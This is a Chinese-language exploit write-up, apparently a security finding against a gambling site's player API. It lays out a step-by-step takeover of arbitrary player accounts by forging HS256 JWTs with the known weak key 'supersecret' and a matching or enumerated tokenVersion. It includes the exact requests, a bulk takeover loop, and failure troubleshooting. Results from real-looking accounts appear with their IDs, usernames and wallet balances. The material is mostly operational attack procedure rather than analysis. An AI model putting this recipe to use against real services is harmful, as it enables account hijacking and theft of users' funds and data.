# 玩家 JWT tokenVersion(ver) 校验绕过：弱密钥伪造 {sub,ver} 完全接管任意真实玩家

## 原理
玩家端 JWT 验签（HS256，弱密钥 "supersecret"）通过后，服务端还要求 payload.ver == users.tokenVersion（payload 缺 ver 按 0 处理）。tokenVersion 是防旧令牌重放的版本号，为小整数；既可用 admin 只读接口精确读出，也可按 0..N 枚举。因此「弱密钥 + userId + ver」三元组即可离线铸造任意玩家的有效访问令牌。

## 前置条件
1. 玩家 JWT 验签密钥为已知弱值（本案 supersecret；admin/employee 侧同一密钥复用另有条目证实：NestJS 管理后台 JWT 弱密钥、password-reset 令牌伪造）。
2. 任一玩家 userId：匿名链获取 —— GET /api/v1/games/global-wins → GET /api/v1/profile/{username}（见关联 info-leak 条目 wulfcasino-player-api-globalwins-profile-anon-username-uuid-harvest）。
3. 该玩家 tokenVersion：有 admin 会话 → GET /api/v1/admin/kyc/users/{userId} 读 user.tokenVersion；无 admin → 按 0..16 枚举（实测样本 0/1/2/16）。

## 步骤
1)（可选，有 admin 会话）读 tokenVersion：
```
GET /api/v1/admin/kyc/users/<userId>
Authorization: Bearer <admin token>
```
→ 200 {...,"user":{"username":"...","tokenVersion":2,...}}

2) 离线铸造令牌：
header {"alg":"HS256","typ":"JWT"}
payload {"sub":"<userId>","ver":<tokenVersion>}
签名 HMAC-SHA256(key="supersecret")
注意：payload 不要带 truthy 的 "type" 字段（会命中 access/refresh 区分逻辑被拒）。

3) 线上验证接管：
```
GET /api/v1/auth/me         Authorization: Bearer <forged>
GET /api/v1/wallet/balance  Authorization: Bearer <forged>
GET /api/v1/redeem/balance  Authorization: Bearer <forged>
```
判据：三者 200 且返回该 userId 的真实资料/余额。实测 {sub:ce7b0a2f-4a96-4d2a-b096-a209c0852f10, ver:2}：
- /auth/me 200 {"id":"ce7b0a2f-...","email":"<REDACTED>","isVerified":true,...}
- /wallet/balance 200 {"userId":"ce7b0a2f-...","wulfCash":34.82,"wulfCoin":1260000,"redeemableWulfCash":34.82}
- /redeem/balance 200 {"availableToWithdraw":34.82,"isKycVerified":true}

## 负向对照（证明判定成立，排除偶然通过）
- 同 uid ver 改 1（实际为 2）→ 401 {"message":"Session expired. Please sign in again.","error":"Unauthorized","statusCode":401}：ver 必须与 tokenVersion 精确相等。
- payload 加 "type":"access" → 401 "This token is not an access token"：玩家令牌不能带 truthy type 字段。
- 仅 {"sub":...} 无 ver：只有 tokenVersion=0 的账号 200（实测自有测试号 0ca53aeb-...=0 与 DownLikeSyndrome=0 均 200）。

## 批量接管
对每个 UUID 遍历 ver=0..16 各签一枚打 /auth/me，200 即接管成功。实测样本：ver=1→User_451190（余额 0.23）、ver=2→User_630393（余额 3.18）、ver=16→Zenlord，均 200，且与 admin 接口读出的 tokenVersion 完全一致；此前这批账号仅 {sub} 伪造全部 401 "Session expired"。批量时注意限速并记录 200/401 分组。

## 失败常见原因
- 401 "Session expired. Please sign in again."：ver 不匹配 → 枚举 0..N，或经 admin KYC 详情读准确值；用户在伪造后被触发登出会使 tokenVersion+1，重读即可。
- 401 "This token is not an access token"：payload 带了 truthy "type" 字段 → 去掉。
- 401 invalid signature：密钥不对，先确认玩家端验签密钥（弱密钥离线比对另见 admin 弱密钥条目的差分方法）。
- 把 admin/employee 侧的 {sub} 伪造直接搬来打玩家端：两端 JWT 面不同，玩家端额外要求 ver 匹配 users.tokenVersion。